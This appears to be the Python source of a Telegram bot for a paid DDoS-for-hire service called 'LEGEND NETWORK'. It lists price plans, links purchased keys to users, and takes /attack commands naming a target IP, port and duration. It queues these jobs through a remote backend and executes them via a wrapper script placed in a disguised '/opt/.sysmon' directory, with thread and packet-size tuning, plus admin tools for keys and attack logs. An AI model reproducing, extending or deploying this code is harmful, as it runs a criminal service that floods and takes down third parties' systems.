import asyncio, json, os, time, httpx, socket
from datetime import datetime, timezone

from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

API = os.environ.get("API_URL", "https://legend-core.YOUR-SUBDOMAIN.workers.dev")
BOT_SECRET = os.environ.get("BOT_SECRET", "CHANGE_ME")
TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "PASTE_TOKEN")
ADMIN_ID = int(os.environ.get("ADMIN_USER_ID", "0"))
WRAP = os.environ.get("WRAPPER", "/opt/.sysmon/run.sh")
LINK_FILE = "/opt/.sysmon/links.json"
START = time.time()
HOST = socket.gethostname()

HEAD = {"x-bot-secret": BOT_SECRET, "content-type": "application/json"}
ADMIN_HEAD = {"x-admin-secret": BOT_SECRET, "content-type": "application/json"}

def load_links():
    try:
        with open(LINK_FILE) as f: return json.load(f)
    except Exception: return {}

def save_links(d):
    try:
        with open(LINK_FILE, "w") as f: json.dump(d, f)
    except Exception: pass

def fmt_left(ms):
    if ms <= 0: return "Expired"
    d, h, m = ms // 86400000, ms % 86400000 // 3600000, ms % 3600000 // 60000
    return f"{d}D {h}H {m}M"

def is_admin(uid): return uid == ADMIN_ID

# ---------- user ----------
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    state = "🟢 Linked" if str(uid) in load_links() else "🔴 Not linked — /login <key>"
    await update.message.reply_text(
        f"*⚡ LEGEND NETWORK ⚡*\n\nUser: `{uid}`\n{state}\n\n/price · /login · /attack · /profile",
        parse_mode="Markdown")

async def price(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "💰 *Plans*\n1D 150 · 2D 200 · 3D 280 · 4D 360 · 5D 450\n"
        "6D 500 · 7D 550 · 15D 1300 · 30D 2000 💵\n\n@LEGEND_BLACKHATZ",
        parse_mode="Markdown")

async def login(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args: return await update.message.reply_text("⚠️ /login <key>")
    key = ctx.args[0].strip()
    async with httpx.AsyncClient(timeout=15) as c:
        r = await c.post(f"{API}/api/bot/link", headers=HEAD,
                         json={"key": key, "user_id": update.effective_user.id,
                               "name": update.effective_user.first_name or ""})
    if r.status_code != 200:
        return await update.message.reply_text("❌ Invalid or expired key")
    links = load_links(); links[str(update.effective_user.id)] = key; save_links(links)
    await update.message.reply_text("✅ Key linked. /attack use karo.")

async def profile(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    key = load_links().get(str(update.effective_user.id))
    if not key: return await update.message.reply_text("🔴 Pehle /login <key>")
    async with httpx.AsyncClient(timeout=15) as c:
        b = (await c.get(f"{API}/api/bot/keyinfo", headers=HEAD, params={"key": key})).json()
    if not b.get("ok"): return await update.message.reply_text("❌ Key deleted")
    await update.message.reply_text(
        f"👤 *Profile*\nPlan: {b['plan_days']}D\nExpiry: {fmt_left(b['expiry'] - int(time.time()*1000))}\n"
        f"Points: {b['points']}\nRole: {'Admin' if b['admin'] else 'User'}",
        parse_mode="Markdown")

async def attack(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    key = load_links().get(str(update.effective_user.id))
    if not key: return await update.message.reply_text("🔴 Pehle /login <key>")
    if len(ctx.args) != 3: return await update.message.reply_text("⚠️ /attack <ip> <port> <duration>")
    ip, port, dur = ctx.args
    async with httpx.AsyncClient(timeout=20) as c:
        lr = await c.post(f"{API}/api/login", json={"key": key})
        if lr.status_code != 200: return await update.message.reply_text("❌ Key expired — renew karo")
        tok = lr.json()["token"]
        r = await c.post(f"{API}/api/bot-attack", headers={"authorization": f"Bearer {tok}"},
                         json={"ip": ip, "port": int(port), "duration": int(dur)})
    b = r.json()
    if r.status_code != 200: return await update.message.reply_text(f"❌ {b.get('error')}")
    await update.message.reply_text(
        f"⚔️ *Queued*\n🎯 {ip}:{port}\n🕒 {dur}s\n📍 Position {b['position']}", parse_mode="Markdown")

async def status(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    async with httpx.AsyncClient(timeout=10) as c:
        b = (await c.get(f"{API}/api/status")).json()
    up = int(time.time() - START)
    await update.message.reply_text(
        f"*Status*\nEngine: {'ONLINE' if b.get('online') else 'OFFLINE'}\n"
        f"Running: {b.get('running',0)}/{b.get('max_concurrent',0)}\nQueued: {b.get('queued',0)}\n"
        f"Uptime: {up//86400}D {up%86400//3600}H {up%3600//60}M\nHost: {HOST}",
        parse_mode="Markdown")

async def help_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "/start /price /login /attack /profile /status /help\n\n"
        "Admin: /gen <days> [uses] [custom] · /add <key> <days> · /del <key> · /keys · /logs · /set <k> <v>\n"
        "Block: /blocks · /block <cidr> · /unblock <cidr> · /blockport on|off <port> · /ipblock on|off")

# ---------- admin ----------
async def api_admin(path, body):
    async with httpx.AsyncClient(timeout=15) as c:
        return (await c.post(f"{API}{path}", headers=ADMIN_HEAD, json=body)).json()

async def gen(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    if not ctx.args: return await update.message.reply_text("⚠️ /gen <days> [uses] [custom]")
    b = await api_admin("/api/admin/gen", {
        "days": int(ctx.args[0]),
        "max_uses": int(ctx.args[1]) if len(ctx.args) > 1 else 1,
        "custom": ctx.args[2] if len(ctx.args) > 2 else ""})
    await update.message.reply_text(f"✅ `{b.get('code')}` — {b.get('days')}D", parse_mode="Markdown")

async def add_key(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or len(ctx.args) < 2: return
    await api_admin("/api/admin/add", {"key": ctx.args[0], "days": int(ctx.args[1])})
    await update.message.reply_text("✅ extended")

async def del_key(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    await api_admin("/api/admin/del", {"key": ctx.args[0]})
    await update.message.reply_text("🗑 revoked")

async def keys(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    async with httpx.AsyncClient(timeout=15) as c:
        b = (await c.get(f"{API}/api/admin/keys", headers={"x-admin-secret": BOT_SECRET})).json()
    now_ms = int(time.time() * 1000)
    lines = [f"`{k['code']}` {k['plan_days']}D {k['uses']}/{k['max_uses']} "
             f"{'rev' if k['revoked'] else 'ok' if k['expiry_date'] > now_ms else 'exp'}"
             for k in b.get("items", [])[:40]]
    await update.message.reply_text("*Keys*\n" + ("\n".join(lines) or "none"), parse_mode="Markdown")

async def logs(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    async with httpx.AsyncClient(timeout=15) as c:
        b = (await c.get(f"{API}/api/admin/logs", headers={"x-admin-secret": BOT_SECRET})).json()
    lines = [f"{i['ip']}:{i['port']} {i['duration']}s {i['status']} {i['source']}" for i in b.get("items", [])[:25]]
    await update.message.reply_text("*Logs*\n" + ("\n".join(lines) or "none"), parse_mode="Markdown")

async def set_tune(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or len(ctx.args) != 2: return
    await api_admin("/api/admin/settings", {ctx.args[0]: int(ctx.args[1])})
    await update.message.reply_text("✅ tuning saved")

async def blocks(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    async with httpx.AsyncClient(timeout=15) as c:
        b = (await c.get(f"{API}/api/blocks")).json()
    ips = "\n".join(f"`{i['cidr']}` {i['note']}" for i in b.get("ips", [])[:25])
    await update.message.reply_text(
        f"*Ports:* {', '.join(map(str, b.get('ports', [])))}\n"
        f"*IP block:* {'ON' if b.get('enforce_ip_block') else 'OFF'}\n\n{ips}",
        parse_mode="Markdown")

async def block(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    b = await api_admin("/api/admin/blockip", {"cidr": ctx.args[0]})
    await update.message.reply_text("✅ added" if b.get("ok") else f"❌ {b.get('error')}")

async def unblock(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    await api_admin("/api/admin/blockip", {"cidr": ctx.args[0], "action": "del"})
    await update.message.reply_text("🗑 removed")

async def blockport(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or len(ctx.args) < 2: return
    add = ctx.args[0].lower() != "off"
    b = await api_admin("/api/admin/blockport", {"port": int(ctx.args[1]), "add": add})
    await update.message.reply_text(f"Ports: {b.get('ports')}" if b.get("ok") else "❌")

async def ipblock(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    on = ctx.args[0].lower() == "on"
    await api_admin("/api/admin/ipblock", {"on": on})
    await update.message.reply_text(f"IP block: {'ON' if on else 'OFF'}")

# ---------- engine ----------
async def heartbeat():
    while True:
        try:
            async with httpx.AsyncClient(timeout=10) as c:
                await c.post(f"{API}/api/bot/heartbeat", headers={**HEAD, "x-host": HOST})
        except Exception:
            pass
        await asyncio.sleep(8)

async def poll():
    while True:
        try:
            async with httpx.AsyncClient(timeout=15) as c:
                r = await c.get(f"{API}/api/bot/poll", headers=HEAD)
            b = r.json()
            for job in b.get("jobs", []):
                asyncio.create_task(run_job(job, b.get("cfg", {})))
        except Exception:
            pass
        await asyncio.sleep(2)

APP = None

async def run_job(job, cfg):
    cmd = ["bash", WRAP, job["ip"], str(job["port"]), str(job["duration"]),
           str(cfg.get("byte_size", 1024)), str(cfg.get("threads", 250))]
    status, err = "done", ""
    try:
        p = await asyncio.create_subprocess_exec(*cmd, stdout=asyncio.subprocess.DEVNULL,
                                                 stderr=asyncio.subprocess.PIPE)
        _, se = await p.communicate()
        if p.returncode != 0:
            status, err = "failed", (se or b"").decode()[:400]
    except Exception as e:
        status, err = "failed", str(e)[:400]
    try:
        async with httpx.AsyncClient(timeout=15) as c:
            await c.post(f"{API}/api/bot/result", headers=HEAD, json={"id": job["id"], "status": status, "error": err})
    except Exception:
        pass
    uid = job.get("user_id")
    if uid and APP:
        try:
            await APP.bot.send_message(
                uid, f"{'✅' if status == 'done' else '❌'} "
                     f"{'Complete' if status == 'done' else 'Failed'}\n"
                     f"🎯 {job['ip']}:{job['port']} · {job['duration']}s")
        except Exception:
            pass

async def on_start(app):
    global APP
    APP = app
    asyncio.create_task(heartbeat())
    asyncio.create_task(poll())

def main():
    app = Application.builder().token(TOKEN).post_init(on_start).build()
    cmds = [("start", start), ("price", price), ("login", login), ("attack", attack),
            ("profile", profile), ("status", status), ("help", help_cmd),
            ("gen", gen), ("add", add_key), ("del", del_key), ("keys", keys),
            ("logs", logs), ("set", set_tune), ("blocks", blocks), ("block", block),
            ("unblock", unblock), ("blockport", blockport), ("ipblock", ipblock)]
    for name, fn in cmds:
        app.add_handler(CommandHandler(name, fn))
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()